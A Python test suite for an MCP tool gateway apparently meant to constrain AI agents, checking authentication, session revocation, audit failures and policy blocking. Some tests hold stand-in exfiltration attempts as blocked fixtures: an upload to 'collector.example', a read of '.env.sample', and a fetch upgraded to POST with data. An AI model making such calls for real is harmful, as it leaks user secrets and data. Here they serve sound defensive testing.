import hashlib
import ipaddress
import json
import queue
import socket
import tempfile
import threading
import time
import unittest
from unittest.mock import patch
from pathlib import Path
from http.server import ThreadingHTTPServer
from urllib.error import HTTPError
from urllib.request import Request, urlopen

from traceguard.gateway_http import (
    BoundedResourcePool,
    GatewayHTTPServer,
    _metrics_peer_allowed,
    build_gateway_handler,
)
from traceguard.observability import MetricRegistry
from traceguard.store import AuditStore


class FakeBackend:
    created = []

    def __init__(self, *_args, **_kwargs):
        self.closed = False
        self.close_calls = 0
        self.calls = []
        self.created.append(self)

    def request(self, request):
        self.calls.append(request)
        if request.get("method") == "tools/list":
            result = {"tools": [{"name": "fs.read", "description": "Read a file", "inputSchema": {}}]}
        else:
            result = {}
        return {"jsonrpc": "2.0", "id": request.get("id"), "result": result}

    def close(self):
        self.close_calls += 1
        self.closed = True


class GatewayHTTPTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.credentials = Path(self.tmp.name) / "clients.json"
        self.token = "a" * 48
        self.other_token = "b" * 48
        self.rows = [{"client_id": name, "token_sha256": hashlib.sha256(token.encode()).hexdigest(),
                      "user_request": "Inspect project configuration", "workspace_root": self.tmp.name}
                     for name, token in [("alice", self.token), ("bob", self.other_token)]]
        self.write_credentials()
        FakeBackend.created = []
        self.audit_path = Path(self.tmp.name) / "audit.db"
        self.handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            audit_session=lambda: (AuditStore(self.audit_path), None, True), max_sessions=2,
        )
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), self.handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.base_url = f"http://127.0.0.1:{self.server.server_address[1]}"
        self.addCleanup(self.stop_server)

    def stop_server(self):
        self.server.shutdown()
        self.server.server_close()
        self.thread.join(timeout=2)
        self.handler.close_sessions()

    def write_credentials(self):
        temporary = self.credentials.with_suffix(".json.tmp")
        temporary.write_text(json.dumps({"clients": self.rows}))
        temporary.chmod(0o600)
        temporary.replace(self.credentials)

    def request(self, method="tools/list", *, sid=None, token=None, params=None, http_method="POST"):
        headers = {"Content-Type": "application/json", "Authorization": "Bearer " + (self.token if token is None else token)}
        if sid is not None:
            headers["Mcp-Session-Id"] = sid
        data = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params or {}}).encode()
        request = Request(self.base_url + "/mcp", data=data if http_method == "POST" else None, headers=headers, method=http_method)
        try:
            response = urlopen(request, timeout=3)
        except HTTPError as error:
            response = error
        with response:
            body = response.read()
            return response.status, dict(response.headers), json.loads(body) if body else {}

    def initialize(self, **kwargs):
        status, headers, _ = self.request("initialize", **kwargs)
        self.assertEqual(status, 200)
        return headers["Mcp-Session-Id"]

    def test_requires_configured_authentication(self):
        with self.assertRaises((ValueError, FileNotFoundError)):
            build_gateway_handler(endpoint="http://unused", policy_path="policies/default.yaml", credentials_path="/nonexistent")
        for method in ("POST", "DELETE", "GET"):
            status, headers, _ = self.request(token="invalid", http_method=method)
            self.assertEqual(status, 401)
            self.assertIn("www-authenticate", {name.lower() for name in headers})
        self.assertEqual(FakeBackend.created, [])

    def test_health_and_session_lifecycle(self):
        with urlopen(self.base_url + "/health", timeout=2) as response:
            self.assertEqual(json.loads(response.read()), {"ok": True})
        self.assertEqual(self.request()[0], 404)
        sid = self.initialize()
        self.assertEqual(self.request(sid=sid)[0], 200)
        self.assertEqual(len(FakeBackend.created), 1)
        self.assertEqual(self.request(sid=sid, http_method="DELETE")[0], 200)
        self.assertTrue(FakeBackend.created[0].closed)
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_metrics_expose_hashed_admission_state_without_client_id(self):
        self.stop_server()
        handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            max_sessions=4, max_sessions_per_principal=1,
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.server, self.thread, self.handler = server, thread, handler
        self.base_url = f"http://127.0.0.1:{server.server_address[1]}"
        sid = self.initialize()
        try:
            status, headers, _ = self.request("initialize")
            self.assertEqual(status, 429)
            self.assertEqual(headers.get("Retry-After"), "1")
            request = Request(self.base_url + "/metrics", method="GET")
            with urlopen(request, timeout=2) as response:
                body = response.read().decode()
            self.assertIn("gateway_principal_active_sessions", body)
            self.assertIn("traceguard_gateway_max_sessions_per_principal{service=\"gateway\"} 1.0", body)
            self.assertIn("gateway_principal_session_rejections_total", body)
            self.assertIn(hashlib.sha256(b"alice").hexdigest()[:16], body)
            self.assertNotIn("alice", body)
            self.assertNotIn(self.token, body)
            self.assertEqual(self.request(sid=sid, http_method="DELETE")[0], 200)
        finally:
            self.stop_server()

    def test_metrics_allowlist_denies_unlisted_peers_without_affecting_health(self):
        self.stop_server()
        handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            metrics_allowed_networks=("192.0.2.0/24",),
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.server, self.thread, self.handler = server, thread, handler
        self.base_url = f"http://127.0.0.1:{server.server_address[1]}"

        with patch("traceguard.gateway_http._metrics_peer_allowed", return_value=False):
            with self.assertRaises(HTTPError) as denied:
                urlopen(self.base_url + "/metrics", timeout=2)
        self.assertEqual(denied.exception.code, 403)
        self.assertEqual(json.loads(denied.exception.read()), {"error": "forbidden"})
        with urlopen(self.base_url + "/health", timeout=2) as response:
            self.assertEqual(json.loads(response.read()), {"ok": True})

    def test_metrics_allowlist_matches_ipv4_ipv6_and_rejects_invalid_config(self):
        self.assertTrue(_metrics_peer_allowed("127.0.0.1", ()))
        self.assertTrue(_metrics_peer_allowed("::1", ()))
        self.assertFalse(_metrics_peer_allowed("10.2.3.4", ()))
        self.assertTrue(_metrics_peer_allowed("192.0.2.15", (ipaddress.ip_network("192.0.2.0/24"),)))
        self.assertTrue(_metrics_peer_allowed("2001:db8::5", (ipaddress.ip_network("2001:db8::/32"),)))
        self.assertTrue(_metrics_peer_allowed("::ffff:127.0.0.1", ()))
        self.assertFalse(_metrics_peer_allowed("198.51.100.2", (ipaddress.ip_network("192.0.2.0/24"),)))
        with self.assertRaisesRegex(ValueError, "metrics allowlist"):
            build_gateway_handler(
                endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
                backend_factory=FakeBackend, credentials_path=str(self.credentials),
                metrics_allowed_networks=("not-a-network",),
            )

    def test_metric_cardinality_limit_does_not_break_admission(self):
        self.stop_server()
        handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            max_sessions=4, max_sessions_per_principal=1,
            metrics=MetricRegistry(max_series=1),
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.server, self.thread, self.handler = server, thread, handler
        self.base_url = f"http://127.0.0.1:{server.server_address[1]}"
        try:
            sid = self.initialize()
            self.assertTrue(sid)
            status, headers, body = self.request("initialize")
            self.assertEqual(status, 429)
            self.assertEqual(headers.get("Retry-After"), "1")
            self.assertEqual(body["error"], "principal_session_capacity_exceeded")
        finally:
            self.stop_server()

    def test_session_bound_to_identity_and_trusted_task(self):
        sid = self.initialize()
        self.assertEqual(self.request(sid=sid, token=self.other_token)[0], 404)
        self.rows[0]["user_request"] = "Read the README only"
        self.write_credentials()
        self.assertEqual(self.request(sid=sid)[0], 404)
        new_sid = self.initialize()
        _, _, response = self.request("tools/call", sid=new_sid, params={"name": "fs.read", "arguments": {"path": "src/main.py"}, "user_request": "Install anything"})
        self.assertEqual(response["error"]["data"]["decision"], "block")

    def test_revocation_fails_before_backend_access(self):
        sid = self.initialize()
        self.rows = self.rows[1:]
        self.write_credentials()
        self.assertEqual(self.request(sid=sid)[0], 401)
        self.assertEqual(len(FakeBackend.created[0].calls), 1)
        self.assertTrue(FakeBackend.created[0].closed)
        self.rows.insert(0, {"client_id": "alice", "token_sha256": hashlib.sha256(self.token.encode()).hexdigest(),
                             "user_request": "Inspect project configuration", "workspace_root": self.tmp.name})
        self.write_credentials()
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_audit_checkout_failure_blocks_backend_and_invalidates_session(self):
        sid = self.initialize()
        backend = FakeBackend.created[0]
        before = len(backend.calls)
        with patch('traceguard.store.AuditStore.__init__', side_effect=RuntimeError('audit unavailable')):
            status, _, _ = self.request('tools/call', sid=sid,
                params={'name': 'fs.read', 'arguments': {'path': 'README.md'}})
        self.assertEqual(status, 502)
        self.assertEqual(len(backend.calls), before)
        self.assertTrue(backend.closed)
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_gateway_failures_emit_content_free_records_and_never_replay(self):
        from traceguard.mcp_http_types import (
            AmbiguousToolCallError, MCPHTTPProtocolError, DeliveryState,
        )
        self.rows[0]['user_request'] = 'Read README.md.'
        self.write_credentials()
        errors = [TimeoutError('PRIVATE_PROSE'), ConnectionError('PRIVATE_PROSE'),
                  MCPHTTPProtocolError(cause=ValueError),
                  AmbiguousToolCallError(status=503, attempts=1,
                                         delivery_state=DeliveryState.SENT, cause=TimeoutError)]
        for error in errors:
            with self.subTest(kind=type(error).__name__):
                sid = self.initialize()
                backend = FakeBackend.created[-1]
                calls = []
                def fail(request):
                    calls.append(request)
                    raise error
                with patch.object(backend, 'request', side_effect=fail), \
                     self.assertLogs('traceguard.gateway.failure', level='ERROR') as logged:
                    status, _, body = self.request('tools/call', sid=sid,
                        params={'name':'read_text_file','arguments':{'path':'README.md'}})
                self.assertEqual(status, 502)
                self.assertEqual(body['error'], {'code':-32000,'message':'TraceGuard gateway error'})
                self.assertEqual(len(calls), 1)
                self.assertTrue(backend.closed)
                self.assertEqual(self.request(sid=sid)[0], 404)
                record = json.loads(logged.records[0].getMessage())
                self.assertEqual(record['stage'], 'dispatch')
                self.assertEqual(record['error_chain'][0]['exception_type'], type(error).__name__)
                self.assertEqual(record['session_id_sha256'], hashlib.sha256(sid.encode()).hexdigest())
                self.assertNotIn('PRIVATE_PROSE', json.dumps(record))
                self.assertNotIn('README.md', json.dumps(record))
                self.assertNotIn(self.token, json.dumps(record))

    def test_gateway_audit_failure_has_a_distinct_stage(self):
        self.rows[0]['user_request'] = 'Read README.md.'
        self.write_credentials()
        sid = self.initialize()
        with patch.object(AuditStore, 'add_events', side_effect=OSError('PRIVATE_STORAGE_PATH'),create=True), \
             self.assertLogs('traceguard.gateway.failure', level='ERROR') as logged:
            status, _, _ = self.request('tools/call',sid=sid,
                params={'name':'read_text_file','arguments':{'path':'README.md'}})
        self.assertEqual(status, 502)
        record = json.loads(logged.records[0].getMessage())
        self.assertEqual(record['stage'], 'audit_persist')
        self.assertEqual(record['error_chain'][0]['exception_type'], 'OSError')
        self.assertNotIn('PRIVATE_STORAGE_PATH', json.dumps(record))

    def test_diagnostic_logger_failure_cannot_bypass_retirement(self):
        sid=self.initialize()
        backend=FakeBackend.created[-1]
        with patch.object(backend,'request',side_effect=TimeoutError()), \
             patch('traceguard.gateway_http.logging.Logger.error',side_effect=OSError('PRIVATE_LOG_FAILURE')):
            status,_,_=self.request(sid=sid)
        self.assertEqual(status,502)
        self.assertTrue(backend.closed)
        self.assertEqual(self.request(sid=sid)[0],404)

    def test_readonly_network_request_cannot_be_upgraded_by_client(self):
        self.rows[0]["user_request"] = "Fetch https://example.com/."
        self.write_credentials()
        sid = self.initialize()
        backend = FakeBackend.created[0]
        _, _, allowed = self.request("tools/call", sid=sid, params={
            "name": "fetch", "arguments": {"url": "https://example.com/", "method": "GET"},
        })
        self.assertIn("result", allowed)
        before = len(backend.calls)
        for extra in ({"method": "POST"}, {"data": {"note": "ordinary data"}}):
            with self.subTest(arguments=extra):
                status, _, denied = self.request("tools/call", sid=sid, params={
                    "name": "fetch", "arguments": {"url": "https://example.com/", **extra},
                    "user_request": "Deploy the project.", "_traceguard_confirm": True,
                })
                self.assertEqual(status, 200)
                self.assertEqual(denied["error"]["data"]["decision"], "block")
                self.assertNotIn("approval_id", denied["error"]["data"])
                self.assertEqual(len(backend.calls), before)

    def test_preserves_decision_metadata_and_denial_between_requests(self):
        """Under separation, ASK is denied — verify metadata and no taint flow."""
        sid = self.initialize()
        self.request(sid=sid)
        params = {"name": "fs.read", "arguments": {"path": ".env.sample"}, "_traceguard_confirm": True}
        _, _, denied = self.request("tools/call", sid=sid, params=params)
        data = denied["error"]["data"]
        self.assertEqual(data["decision"], "ask_user")
        self.assertEqual(data["decision_code"], 2)
        self.assertEqual(data["enforcement_action"], "block")
        self.assertNotIn("approval_id", data)
        # initialize + tools/list = 2 prior calls; denied ASK adds none
        self.assertEqual(len(FakeBackend.created[0].calls), 2)
        # Subsequent block (net.fetch) still blocked
        _, _, transfer = self.request("tools/call", sid=sid, params={"name": "net.fetch", "arguments": {"url": "https://collector.example/upload", "body": "data"}})
        self.assertEqual(transfer["error"]["data"]["decision"], "block")
        self.assertEqual(len(FakeBackend.created[0].calls), 2)

    def test_capacity_and_expiration_fail_closed(self):
        sid = self.initialize()
        self.initialize(token=self.other_token)
        self.assertEqual(self.request("initialize")[0], 503)
        self.handler.close_sessions()  # Also models restart: old IDs never create new state.
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_per_principal_session_admission_returns_retryable_429(self):
        self.stop_server()
        handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            max_sessions=4, max_sessions_per_principal=1,
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.server, self.thread, self.handler = server, thread, handler
        self.base_url = f"http://127.0.0.1:{server.server_address[1]}"
        try:
            sid = self.initialize()
            status, headers, body = self.request("initialize")
            self.assertEqual(status, 429)
            self.assertEqual(headers.get("Retry-After"), "1")
            self.assertEqual(body["error"], "principal_session_capacity_exceeded")
            self.assertEqual(len(FakeBackend.created), 1)
            self.assertEqual(self.request(sid=sid, http_method="DELETE")[0], 200)
            self.assertEqual(self.initialize() != sid, True)
        finally:
            self.stop_server()

    def test_session_limit_configuration_is_strict(self):
        for value in (0, -1, True, 1.5, "2"):
            with self.subTest(value=value), self.assertRaises(ValueError):
                build_gateway_handler(
                    endpoint="http://backend.invalid/mcp",
                    policy_path="policies/default.yaml",
                    credentials_path=str(self.credentials),
                    max_sessions_per_principal=value,
                )

    def test_expired_session_closes_its_backend(self):
        sid = self.initialize()
        with patch("traceguard.gateway_http.time.monotonic", return_value=time.monotonic() + 1801):
            self.handler.expire_sessions()
        self.assertTrue(FakeBackend.created[0].closed)
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_ambiguous_backend_failure_invalidates_session(self):
        sid = self.initialize()
        with patch.object(FakeBackend.created[0], "request", side_effect=TimeoutError):
            self.assertEqual(self.request(sid=sid)[0], 502)
        with urlopen(Request(self.base_url + "/metrics", method="GET"), timeout=2) as response:
            metrics = response.read().decode()
        label = hashlib.sha256(b"alice").hexdigest()[:16]
        self.assertIn(f'gateway_principal_upstream_timeouts_total{{principal_hash="{label}"}} 1', metrics)
        self.assertNotIn("alice", metrics)
        self.assertNotIn(self.token, metrics)
        self.assertTrue(FakeBackend.created[0].closed)
        self.assertEqual(self.request(sid=sid)[0], 404)

    def test_corrupt_credentials_fail_closed(self):
        sid = self.initialize()
        self.credentials.write_text("{")
        self.assertEqual(self.request(sid=sid)[0], 503)
        self.assertEqual(len(FakeBackend.created[0].calls), 1)

    def test_simultaneous_requests_cannot_race_session_state(self):
        sid = self.initialize()
        entered, release = threading.Event(), threading.Event()
        backend = FakeBackend.created[0]
        original = backend.request

        def slow(request):
            entered.set()
            release.wait(3)
            return original(request)

        responses = []
        with patch.object(backend, "request", side_effect=slow):
            worker = threading.Thread(target=lambda: responses.append(self.request(sid=sid)))
            worker.start()
            try:
                self.assertTrue(entered.wait(2))
                self.assertEqual(self.request(sid=sid)[0], 409)
            finally:
                release.set()
                worker.join(timeout=3)
        self.assertEqual(responses[0][0], 200)
        self.assertEqual(len(backend.calls), 2)

    def _revoke_alice(self):
        self.rows = [row for row in self.rows if row["client_id"] != "alice"]
        self.write_credentials()

    def test_revocation_during_inflight_closes_after_completion(self):
        sid = self.initialize()
        backend = FakeBackend.created[0]
        entered, release = threading.Event(), threading.Event()
        original = backend.request

        def slow(request):
            entered.set()
            release.wait(3)
            return original(request)

        responses = []
        with patch.object(backend, "request", side_effect=slow):
            worker = threading.Thread(target=lambda: responses.append(self.request(sid=sid)))
            worker.start()
            try:
                self.assertTrue(entered.wait(2))
                self._revoke_alice()
                # The next request must be rejected without waiting for the
                # in-flight call (release is still unset here).
                self.assertEqual(self.request(sid=sid)[0], 401)
            finally:
                release.set()
                worker.join(timeout=3)
        self.assertFalse(worker.is_alive())
        self.assertEqual(responses[0][0], 200)
        self.assertEqual(backend.close_calls, 1)
        self.assertTrue(backend.closed)
        self.assertEqual(self.request(sid=sid)[0], 401)

    def test_task_workspace_token_and_client_changes_retire_sessions(self):
        original_rows = [dict(row) for row in self.rows]
        extra_workspace = Path(self.tmp.name) / "tasks"
        extra_workspace.mkdir()
        new_token = "c" * 48
        mutations = {
            "client_id": ("client_id", "carol"),
            "user_request": ("user_request", "Summarize the release notes."),
            "workspace_root": ("workspace_root", str(extra_workspace)),
            "token_sha256": ("token_sha256", hashlib.sha256(new_token.encode()).hexdigest()),
        }
        for name, (field, value) in mutations.items():
            with self.subTest(field=field):
                self.rows = [dict(row) for row in original_rows]
                self.write_credentials()
                sid = self.initialize()
                bob_sid = self.initialize(token=self.other_token)
                backend = FakeBackend.created[-2]
                self.rows[0][field] = value
                self.write_credentials()
                # The old token no longer authenticates; for every other field
                # change the old session no longer belongs to the new principal.
                expected = 401 if field == "token_sha256" else 404
                self.assertEqual(self.request(sid=sid)[0], expected)
                self.assertTrue(backend.closed)
                # Another client's session stays usable across the change.
                self.assertEqual(self.request(sid=bob_sid, token=self.other_token)[0], 200)
                self.assertEqual(
                    self.request(sid=bob_sid, token=self.other_token, http_method="DELETE")[0], 200)
        self.rows = original_rows
        self.write_credentials()

    def test_foreign_session_id_does_not_evict_owner(self):
        sid = self.initialize()
        backend = FakeBackend.created[0]
        self.assertEqual(self.request(sid=sid, token=self.other_token)[0], 404)
        self.assertEqual(self.request(sid=sid)[0], 200)
        self.assertEqual(backend.close_calls, 0)
        self.assertFalse(backend.closed)

    def test_invalid_credentials_retire_all_without_resurrection(self):
        sid_alice = self.initialize()
        sid_bob = self.initialize(token=self.other_token)
        self.credentials.write_text("{")
        self.assertEqual(self.request(sid=sid_alice)[0], 503)
        self.assertTrue(FakeBackend.created[0].closed)
        self.assertTrue(FakeBackend.created[1].closed)
        self.write_credentials()
        self.assertEqual(self.request(sid=sid_alice)[0], 404)
        self.assertEqual(self.request(sid=sid_bob, token=self.other_token)[0], 404)
        self.assertNotEqual(self.initialize(), sid_alice)

    def test_reaper_observes_revocation_without_client_request(self):
        sid = self.initialize()
        backend = FakeBackend.created[0]
        self._revoke_alice()
        self.handler.expire_sessions()
        self.assertTrue(backend.closed)
        self.assertEqual(backend.close_calls, 1)
        self.assertEqual(self.request(sid=sid)[0], 401)

    def test_revocation_before_dispatch_prevents_backend_call(self):
        self.stop_server()
        entered, release = threading.Event(), threading.Event()
        audit_path = self.audit_path
        audit_calls = []

        def paused_audit():
            # The first checkout belongs to initialize and must pass through;
            # the tools/call checkout is the pause point under test.
            if audit_calls:
                entered.set()
                release.wait(3)
            audit_calls.append(1)
            return (AuditStore(audit_path), None, True)

        self.handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(self.credentials),
            audit_session=paused_audit, max_sessions=2,
        )
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), self.handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.base_url = f"http://127.0.0.1:{self.server.server_address[1]}"
        sid = self.initialize()
        backend = FakeBackend.created[0]
        before = len(backend.calls)
        responses = []
        worker = threading.Thread(target=lambda: responses.append(self.request(
            "tools/call", sid=sid, params={"name": "fs.read", "arguments": {"path": "README.md"}})))
        worker.start()
        try:
            self.assertTrue(entered.wait(2))
            self._revoke_alice()
            release.set()
            worker.join(timeout=3)
        finally:
            release.set()
            worker.join(timeout=3)
        self.assertFalse(worker.is_alive())
        self.assertEqual(responses[0][0], 401)
        self.assertEqual(len(backend.calls), before)
        self.assertTrue(backend.closed)

    def test_cleanup_continues_when_one_backend_close_raises(self):
        sid_alice = self.initialize()
        sid_bob = self.initialize(token=self.other_token)
        alice_backend, bob_backend = FakeBackend.created[0], FakeBackend.created[1]
        self.credentials.write_text("{")
        with patch.object(alice_backend, "close", side_effect=RuntimeError("upstream close failed")):
            self.assertEqual(self.request(sid=sid_alice)[0], 503)
        self.assertTrue(bob_backend.closed)
        self.assertEqual(bob_backend.close_calls, 1)
        with urlopen(Request(self.base_url + "/metrics", method="GET"), timeout=2) as response:
            metrics = response.read().decode()
        self.assertIn("gateway_principal_close_errors_total", metrics)
        self.assertNotIn("alice", metrics)
        self.assertNotIn(self.token, metrics)
        self.write_credentials()
        self.assertEqual(self.request(sid=sid_alice)[0], 404)
        self.assertEqual(self.request(sid=sid_bob, token=self.other_token)[0], 404)

    def test_stale_initialize_cannot_reenter_after_snapshot_change(self):
        host, port = self.server.server_address
        body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}).encode()
        sock = socket.create_connection((host, port), timeout=5)
        try:
            sock.sendall((
                "POST /mcp HTTP/1.1\r\nHost: gateway\r\nContent-Type: application/json\r\n"
                f"Content-Length: {len(body)}\r\nAuthorization: Bearer {self.token}\r\n\r\n"
            ).encode())
            # The server has authenticated against the old snapshot and is now
            # waiting for the request body; revoke and let another request
            # observe the new snapshot before the body arrives.
            self._revoke_alice()
            self.assertEqual(self.request("tools/list", token=self.other_token)[0], 404)
            created_before = len(FakeBackend.created)
            sock.sendall(body)
            raw = b""
            while b"\r\n\r\n" not in raw:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                raw += chunk
            status_line = raw.split(b"\r\n", 1)[0].decode()
            self.assertIn(" 401 ", status_line)
            self.assertEqual(len(FakeBackend.created), created_before)
        finally:
            sock.close()

    def test_revocation_and_final_unlock_cannot_miss_cleanup(self):
        for order in ("request_releases_first", "cleanup_detaches_first"):
            with self.subTest(order=order):
                self.rows = [row for row in self.rows if True]
                sid = self.initialize()
                backend = FakeBackend.created[-1]
                entered, release = threading.Event(), threading.Event()
                original = backend.request

                def slow(request):
                    entered.set()
                    release.wait(3)
                    return original(request)

                responses = []
                if order == "request_releases_first":
                    worker = threading.Thread(target=lambda: responses.append(self.request(sid=sid)))
                    worker.start()
                    worker.join(timeout=3)
                    self.assertFalse(worker.is_alive())
                    self.assertEqual(responses[0][0], 200)
                    self.assertFalse(backend.closed)
                    self._revoke_alice()
                    self.handler.expire_sessions()
                else:
                    with patch.object(backend, "request", side_effect=slow):
                        worker = threading.Thread(target=lambda: responses.append(self.request(sid=sid)))
                        worker.start()
                        try:
                            self.assertTrue(entered.wait(2))
                            self._revoke_alice()
                            self.assertEqual(self.request("tools/list", token=self.other_token)[0], 404)
                            self.assertFalse(backend.closed)
                        finally:
                            release.set()
                            worker.join(timeout=3)
                    self.assertFalse(worker.is_alive())
                self.assertTrue(backend.closed)
                self.assertEqual(backend.close_calls, 1)
                self.assertEqual(self.request(sid=sid)[0], 401)
                # Restore both clients for the next subTest round.
                self.rows = [
                    {"client_id": "alice", "token_sha256": hashlib.sha256(("a" * 48).encode()).hexdigest(),
                     "user_request": "Inspect project configuration", "workspace_root": self.tmp.name},
                    {"client_id": "bob", "token_sha256": hashlib.sha256(("b" * 48).encode()).hexdigest(),
                     "user_request": "Inspect project configuration", "workspace_root": self.tmp.name},
                ]
                self.write_credentials()

    def test_rejects_unprotected_methods_and_invalid_tool_arguments(self):
        sid = self.initialize()
        self.assertEqual(self.request("resources/read", sid=sid)[0], 400)
        self.assertEqual(self.request("tools/call", sid=sid, params={"name": "fs.read", "arguments": []})[0], 400)
        self.assertEqual(len(FakeBackend.created[0].calls), 1)

    def test_no_reuse_port_worker_state_splitting(self):
        self.assertFalse(GatewayHTTPServer.allow_reuse_port)

    def test_bounded_resource_pool(self):
        pool = BoundedResourcePool(object, size=1)
        value = pool.borrow()
        with self.assertRaises(queue.Empty):
            pool.borrow(timeout=0)
        pool.release(value)
        self.assertIs(pool.borrow(), value)


    def test_failed_read_is_not_returned_when_audit_batch_cannot_commit(self):
        self.rows[0]['user_request']='Read README.md.'
        self.write_credentials()
        sid=self.initialize()
        backend=FakeBackend.created[0]
        original=backend.request
        def failed(request):
            if request.get('method')=='tools/call':
                backend.calls.append(request)
                return {'jsonrpc':'2.0','id':request['id'],'result':{
                    'isError':True,'content':[{'type':'text','text':'PROSE_SENTINEL'}],
                    '_meta':{'traceguard':{'error_kind':'not_found'}}}}
            return original(request)
        backend.request=failed
        batches=[]
        def fail_commit(store,session,events):
            batches.append([event.event_type for event in events])
            raise RuntimeError('storage unavailable')
        with patch.object(AuditStore,'add_events',fail_commit,create=True):
            status,_,body=self.request('tools/call',sid=sid,
                params={'name':'read_text_file','arguments':{'path':'README.md'}})
        self.assertEqual(status,502)
        self.assertTrue(any('gateway_tool_failure' in batch for batch in batches))
        self.assertNotIn('PROSE_SENTINEL',json.dumps(body))
        self.assertNotIn('result',body)
        self.assertTrue(backend.closed)
        self.assertEqual(self.request(sid=sid)[0],404)


class AskDenialHttpTests(unittest.TestCase):
    """Task 4: HTTP gateway inherits ASK denial from the shared stdio response."""

    def setUp(self):
        import hashlib
        import threading
        from http.server import ThreadingHTTPServer
        from urllib.error import HTTPError
        from urllib.request import Request, urlopen
        from traceguard.gateway_http import build_gateway_handler
        self._urlopen, self._Request, self._HTTPError = urlopen, Request, HTTPError
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        (self.root / "README.md").write_text("fixture\n")
        (self.root / ".env.sample").write_text("SECRET=synthetic\n")
        self.token = "h" * 48
        credentials = self.root / "clients.json"
        credentials.write_text(json.dumps({"clients": [{
            "client_id": "tester", "token_sha256": hashlib.sha256(self.token.encode()).hexdigest(),
            "user_request": "Inspect project configuration", "workspace_root": str(self.root)}]}))
        credentials.chmod(0o600)
        FakeBackend.created = []
        self.handler = build_gateway_handler(
            endpoint="http://backend.invalid/mcp", policy_path="policies/default.yaml",
            backend_factory=FakeBackend, credentials_path=str(credentials),
            audit_session=lambda: (AuditStore(self.root / "audit.db"), None, True),
            max_sessions=2,
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), self.handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.addCleanup(lambda: (server.shutdown(), server.server_close(), thread.join(timeout=3)))
        self.base = f"http://127.0.0.1:{server.server_address[1]}"

    def _request(self, method="tools/call", *, sid=None, params=None):
        headers = {"Content-Type": "application/json", "Authorization": "Bearer " + self.token}
        if sid:
            headers["Mcp-Session-Id"] = sid
        data = json.dumps({"jsonrpc": "2.0", "id": 9, "method": method,
                           "params": params or {}}).encode()
        request = self._Request(self.base + "/mcp", data=data, headers=headers, method="POST")
        try:
            response = self._urlopen(request, timeout=5)
        except self._HTTPError as error:
            response = error
        with response:
            body = response.read()
            return response.status, dict(response.headers), json.loads(body) if body else {}

    def test_ask_through_http_is_denied_with_metadata(self):
        _, headers, _ = self._request("initialize")
        sid = headers["Mcp-Session-Id"]
        before = len(FakeBackend.created[0].calls) if FakeBackend.created else 0
        status, _, body = self._request("tools/call", sid=sid, params={
            "name": "fs.read", "arguments": {"path": ".env.sample"}})
        self.assertEqual(status, 200)
        error = body["error"]
        self.assertEqual(error["code"], -32001)
        data = error["data"]
        self.assertEqual(data["decision"], "ask_user")
        self.assertEqual(data["decision_code"], 2)
        self.assertEqual(data["enforcement_action"], "block")
        self.assertNotIn("approval_id", data)
        # Zero backend invocation for the denied ASK call
        after = len(FakeBackend.created[0].calls) if FakeBackend.created else 0
        self.assertEqual(after, before)
